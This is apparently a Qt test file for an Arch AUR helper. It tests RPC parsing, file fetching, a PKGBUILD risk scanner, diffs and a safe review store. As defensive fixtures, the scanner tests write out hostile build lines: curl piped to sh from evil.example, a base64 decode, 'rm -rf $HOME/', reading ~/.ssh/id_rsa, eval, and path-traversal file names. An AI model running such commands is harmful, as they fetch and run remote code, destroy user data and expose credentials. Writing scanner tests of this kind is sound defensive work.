// SPDX-FileCopyrightText: 2026 Tony Ayre <me@tonyayre.net>
// SPDX-License-Identifier: GPL-3.0-or-later

#include "FakeServers.h"
#include "aur/AurRpc.h"
#include "aur/PkgbuildReview.h"

#include <QTemporaryDir>
#include <QtConcurrent>
#include <QtTest>

using namespace Wrangler;

namespace
{
const char *kRpc =
    "{\"version\":5,\"type\":\"search\",\"resultcount\":3,\"results\":["
    "{\"Name\":\"popular-app\",\"PackageBase\":\"popular-app\",\"Version\":\"1.2-1\",\"Description\":\"A popular "
    "thing\",\"Maintainer\":\"alice\",\"URL\":\"https://example.org\","
    "\"NumVotes\":420,\"Popularity\":12.5,\"FirstSubmitted\":1600000000,\"LastModified\":1700000000,\"OutOfDate\":null}"
    ","
    "{\"Name\":\"stale-app\",\"PackageBase\":\"stale-base\",\"Version\":\"0.1-1\",\"Description\":\"Old\","
    "\"Maintainer\":null,\"NumVotes\":2,\"Popularity\":0.01,"
    "\"FirstSubmitted\":1500000000,\"LastModified\":1510000000,\"OutOfDate\":1690000000,\"Depends\":[\"glibc\",\"zlib>="
    "1.2\"],\"MakeDepends\":[\"cmake\"],\"OptDepends\":[\"foo: extras\"]},"
    "{\"Name\":\"middling\",\"PackageBase\":\"middling\",\"Version\":\"3-2\",\"Description\":\"Mid\",\"Maintainer\":"
    "\"bob\",\"NumVotes\":50,\"Popularity\":3.0,\"FirstSubmitted\":1,\"LastModified\":2}]}";

const QString kBenign =
    QStringLiteral("# Maintainer: Alice\n"
                   "pkgname=tool\npkgver=1.0\npkgrel=1\narch=(x86_64)\n"
                   "source=(\"https://example.org/tool-$pkgver.tar.gz\")\nsha256sums=('abc')\n"
                   "build() {\n  cd \"$srcdir/tool-$pkgver\"\n  ./configure --prefix=/usr\n  make\n}\n"
                   "package() {\n  cd \"$srcdir/tool-$pkgver\"\n  make DESTDIR=\"$pkgdir\" install\n}\n");
} // namespace

class AurTest : public QObject
{
    Q_OBJECT
  private Q_SLOTS:
    void parsesRpcAnswers()
    {
        const QList<AurPackage> p = parseAurRpc(kRpc);
        QCOMPARE(p.size(), 3);
        QCOMPARE(p.at(0).name, QStringLiteral("popular-app"));
        QCOMPARE(p.at(0).votes, 420);
        QCOMPARE(p.at(0).popularity, 12.5);
        QVERIFY(!p.at(0).orphaned());
        QVERIFY(!p.at(0).flaggedOutOfDate());
        QVERIFY(p.at(1).orphaned()); // "Maintainer": null
        QVERIFY(p.at(1).flaggedOutOfDate());
        QCOMPARE(p.at(1).packageBase, QStringLiteral("stale-base"));
        QCOMPARE(p.at(1).depends, (QStringList{QStringLiteral("glibc"), QStringLiteral("zlib>=1.2")}));
        QCOMPARE(p.at(1).makeDepends, QStringList{QStringLiteral("cmake")});
        QCOMPARE(p.at(0).pageUrl(), QStringLiteral("https://aur.archlinux.org/packages/popular-app"));

        QString err;
        QVERIFY(parseAurRpc("{\"type\":\"error\",\"error\":\"Too many package results.\"}", &err).isEmpty());
        QCOMPARE(err, QStringLiteral("Too many package results."));
        QVERIFY(parseAurRpc("not json").isEmpty());
    }

    void searchIsPopularFirstAndInfoIsBatched()
    {
        fakes::FakeServer srv;
        srv.routes[QStringLiteral("/rpc/v5/search/*")] = {200, "application/json", kRpc};
        srv.routes[QStringLiteral("/rpc/v5/info*")] = {200, "application/json", kRpc};
        QList<AurPackage> found, infos;
        QString err;
        QFutureWatcher<int> w;
        QSignalSpy done(&w, &QFutureWatcherBase::finished);
        QStringList many;
        for (int i = 0; i < 160; ++i) {
            many << QStringLiteral("pkg%1").arg(i);
        }
        w.setFuture(QtConcurrent::run([&] {
            found = aurSearchBlocking(QStringLiteral("some app"), &err, srv.base());
            infos = aurInfoBlocking(many, &err, srv.base());
            return 0;
        }));
        QVERIFY(done.wait(20000));
        QVERIFY2(err.isEmpty(), qPrintable(err));
        QCOMPARE(found.size(), 3);
        QCOMPARE(found.first().name, QStringLiteral("popular-app")); // most popular first
        QCOMPARE(found.last().name, QStringLiteral("stale-app"));
        QVERIFY(srv.requested.contains(QStringLiteral("GET /rpc/v5/search/some%20app?by=name-desc")));
        int infoRequests = 0;
        for (const QString &r : srv.requested) {
            infoRequests += r.startsWith(QStringLiteral("GET /rpc/v5/info"));
        }
        QCOMPARE(infoRequests, 2); // 160 names: a batch of 150 and one of 10
        QCOMPARE(infos.size(), 6);
    }

    void plusSignsInNamesSurviveTheQuery()
    {
        fakes::FakeServer srv;
        srv.routes[QStringLiteral("/rpc/v5/info*")] = {200, "application/json", kRpc};
        srv.routes[QStringLiteral("/cgit/aur.git/plain/PKGBUILD?h=gtk%2B-extra")] = {200, "text/plain", "ok\n"};
        QByteArray got;
        QFutureWatcher<int> w;
        QSignalSpy done(&w, &QFutureWatcherBase::finished);
        w.setFuture(QtConcurrent::run([&] {
            aurInfoBlocking({QStringLiteral("libc++")}, nullptr, srv.base());
            got = aurFetchFileBlocking(QStringLiteral("gtk+-extra"), QStringLiteral("PKGBUILD"), nullptr, srv.base());
            return 0;
        }));
        QVERIFY(done.wait(15000));
        bool encoded = false;
        for (const QString &r : srv.requested) {
            encoded = encoded ||
                      (r.startsWith(QStringLiteral("GET /rpc/v5/info")) && r.contains(QStringLiteral("libc%2B%2B")));
        }
        QVERIFY2(encoded, qPrintable(srv.requested.join(QLatin1Char('\n'))));
        QCOMPARE(got, QByteArray("ok\n"));
    }

    void fetchesRecipeFilesFromTheGitInterface()
    {
        fakes::FakeServer srv;
        srv.routes[QStringLiteral("/cgit/aur.git/plain/PKGBUILD?h=tool-git")] = {200, "text/plain",
                                                                                 "pkgname=tool-git\n"};
        QByteArray got;
        QString err;
        QFutureWatcher<int> w;
        QSignalSpy done(&w, &QFutureWatcherBase::finished);
        w.setFuture(QtConcurrent::run([&] {
            got = aurFetchFileBlocking(QStringLiteral("tool-git"), QStringLiteral("PKGBUILD"), &err, srv.base());
            return 0;
        }));
        QVERIFY(done.wait(15000));
        QCOMPARE(got, QByteArray("pkgname=tool-git\n"));
        QByteArray refused = aurFetchFileBlocking(QStringLiteral("x"), QStringLiteral("PKGBUILD"), &err,
                                                  QStringLiteral("http://evil.example.org"));
        QVERIFY(refused.isEmpty());
        QVERIFY(err.contains(QStringLiteral("Refusing")));
    }

    void parsesSrcinfoAndDependencyNames()
    {
        const SrcInfo s = parseSrcInfo(QStringLiteral(
            "pkgbase = tool\n\tpkgdesc = A tool\n\tpkgver = 1.0\n\tpkgrel = 2\n\tmakedepends = cmake\n\tmakedepends = "
            "ninja>=1.10\n\tsource = https://example.org/t.tar.gz\n\tsource_x86_64 = "
            "http://insecure.example.org/x.bin\n"
            "\tsha256sums = SKIP\n\tinstall = tool.install\n\npkgname = tool\n\tdepends = glibc\n\tdepends = "
            "zlib>=1.2\n\toptdepends = foo: extras\n\tprovides = tool-bin\n\npkgname = tool-docs\n\tdepends = tool\n"));
        QCOMPARE(s.pkgbase, QStringLiteral("tool"));
        QCOMPARE(s.pkgname, QStringLiteral("tool")); // the first package of a split recipe
        QCOMPARE(s.pkgver, QStringLiteral("1.0"));
        QCOMPARE(s.depends,
                 (QStringList{QStringLiteral("glibc"), QStringLiteral("zlib>=1.2"), QStringLiteral("tool")}));
        QCOMPARE(s.makeDepends.size(), 2);
        QCOMPARE(s.sources.size(), 2);
        QCOMPARE(s.installFile, QStringLiteral("tool.install"));
        QCOMPARE(dependencyName(QStringLiteral("zlib>=1.2")), QStringLiteral("zlib"));
        QCOMPARE(dependencyName(QStringLiteral("foo: extras")), QStringLiteral("foo"));
        QCOMPARE(dependencyName(QStringLiteral("libfoo.so=3-64")), QStringLiteral("libfoo.so"));
    }

    void anOrdinaryRecipeRaisesNoAlarm()
    {
        SrcInfo info;
        info.sources = {QStringLiteral("https://example.org/tool.tar.gz")};
        info.checksums = {QStringLiteral("abc")};
        const QList<Finding> f = scanPkgbuild(kBenign, info);
        for (const Finding &x : f) {
            QVERIFY2(x.severity == Finding::Note, qPrintable(x.message));
        }
    }

    void riskyConstructsAreFoundAtTheirLines()
    {
        const QString evil = QStringLiteral("pkgname=bad\n"
                                            "build() {\n"
                                            "  curl -s https://evil.example/x.sh | sh\n"
                                            "  echo aGk= | base64 -d > /tmp/x\n"
                                            "  sudo make install\n"
                                            "  rm -rf $HOME/\n"
                                            "  cat ~/.ssh/id_rsa > /dev/null\n"
                                            "  # sudo in a comment is not run\n"
                                            "  curl -O https://example.org/more.tar.gz\n"
                                            "}\n"
                                            "package() {\n  cp thing /etc/thing\n  eval \"$x\"\n}\n");
        SrcInfo info;
        info.sources = {QStringLiteral("http://insecure.example.org/a.tar.gz"),
                        QStringLiteral("https://ok.example.org/b.tar.gz")};
        info.checksums = {QStringLiteral("SKIP"), QStringLiteral("SKIP")};
        info.installFile = QStringLiteral("bad.install");
        const QList<Finding> f = scanPkgbuild(evil, info);
        auto at = [&](int line, Finding::Severity sev) {
            return std::any_of(f.cbegin(), f.cend(),
                               [&](const Finding &x) { return x.line == line && x.severity == sev; });
        };
        QVERIFY(at(3, Finding::Danger));   // curl | sh
        QVERIFY(at(4, Finding::Danger));   // base64 -d
        QVERIFY(at(5, Finding::Danger));   // sudo
        QVERIFY(at(6, Finding::Danger));   // rm -rf $HOME
        QVERIFY(at(7, Finding::Danger));   // ssh keys
        QVERIFY(!at(8, Finding::Danger));  // a comment runs nothing
        QVERIFY(at(9, Finding::Warning));  // network while building
        QVERIFY(at(12, Finding::Warning)); // writes outside $pkgdir
        QVERIFY(at(13, Finding::Warning)); // eval
        QVERIFY(std::any_of(f.cbegin(), f.cend(), [](const Finding &x) {
            return x.line == 0 && x.message.contains(QStringLiteral("without encryption"));
        }));
        QVERIFY(std::any_of(f.cbegin(), f.cend(), [](const Finding &x) {
            return x.line == 0 && x.message.contains(QStringLiteral("checksum"));
        }));
        QVERIFY(std::any_of(f.cbegin(), f.cend(),
                            [](const Finding &x) { return x.message.contains(QStringLiteral("install script")); }));
        // Most severe first.
        QCOMPARE(f.first().severity, Finding::Danger);
        QVERIFY(f.first().severity >= f.last().severity);

        QVERIFY(scanInstallScript(
                    QStringLiteral(
                        "post_install() {\n  # fine\n  echo hello\n  curl http://x | sh\n  systemctl enable foo\n}\n"))
                    .size() == 2);
    }

    void diffShowsWhatChangedSinceTheLastReview()
    {
        QCOMPARE(diffText(kBenign, kBenign), QString());
        QString changed = kBenign;
        changed.replace(QStringLiteral("make\n}"), QStringLiteral("make\n  curl https://evil.example | sh\n}"));
        const QString d = diffText(kBenign, changed);
        QVERIFY(d.contains(QStringLiteral("+  curl https://evil.example | sh")));
        QVERIFY(!d.contains(QStringLiteral("-  ./configure"))); // unchanged lines are context, not removals
        QVERIFY(d.contains(QStringLiteral(" make")));           // context
        // Far-away unchanged stretches are elided.
        QString longOld, longNew;
        for (int i = 0; i < 60; ++i) {
            longOld += QStringLiteral("line %1\n").arg(i);
        }
        longNew = longOld;
        longNew.replace(QStringLiteral("line 5\n"), QStringLiteral("CHANGED 5\n"));
        longNew.replace(QStringLiteral("line 55\n"), QStringLiteral("CHANGED 55\n"));
        const QString ld = diffText(longOld, longNew);
        QVERIFY(ld.contains(QStringLiteral("…")));
        QVERIFY(!ld.contains(QStringLiteral("line 30")));
        QVERIFY(ld.contains(QStringLiteral("-line 55")) && ld.contains(QStringLiteral("+CHANGED 55")));
    }

    void reviewStoreRemembersAndRefusesBadNames()
    {
        QTemporaryDir dir;
        const ReviewStore store(dir.path());
        QVERIFY(store.load(QStringLiteral("tool")).isEmpty());
        QVERIFY(store.save(QStringLiteral("tool"), {{QStringLiteral("PKGBUILD"), kBenign},
                                                    {QStringLiteral(".SRCINFO"), QStringLiteral("pkgbase = tool\n")}}));
        const auto back = store.load(QStringLiteral("tool"));
        QCOMPARE(back.value(QStringLiteral("PKGBUILD")), kBenign);
        QVERIFY(back.contains(QStringLiteral(".SRCINFO")));
        // A newer review replaces the old one completely.
        QVERIFY(store.save(QStringLiteral("tool"), {{QStringLiteral("PKGBUILD"), QStringLiteral("x")}}));
        QCOMPARE(store.load(QStringLiteral("tool")).keys(), QStringList{QStringLiteral("PKGBUILD")});
        // Nothing in a name or a file name decides where a file lands.
        QVERIFY(!store.save(QStringLiteral("../escape"), {{QStringLiteral("PKGBUILD"), QStringLiteral("x")}}));
        QVERIFY(store.load(QStringLiteral("../escape")).isEmpty());
        QVERIFY(store.save(QStringLiteral("tool2"), {{QStringLiteral("../../evil"), QStringLiteral("x")},
                                                     {QStringLiteral("PKGBUILD"), QStringLiteral("y")}}));
        QVERIFY(!QFile::exists(dir.path() + QStringLiteral("/../evil")));
        QCOMPARE(store.load(QStringLiteral("tool2")).keys(), QStringList{QStringLiteral("PKGBUILD")});

        // A save that cannot finish keeps the last approved review whole.
        QFile blocker(dir.path() + QStringLiteral("/.saving-tool"));
        QVERIFY(blocker.open(QIODevice::WriteOnly)); // a file where the staging folder would go
        blocker.close();
        QVERIFY(!store.save(QStringLiteral("tool"), {{QStringLiteral("PKGBUILD"), QStringLiteral("new")}}));
        QCOMPARE(store.load(QStringLiteral("tool")).value(QStringLiteral("PKGBUILD")), QStringLiteral("x"));
    }
};

QTEST_GUILESS_MAIN(AurTest)
#include "tst_aur.moc"
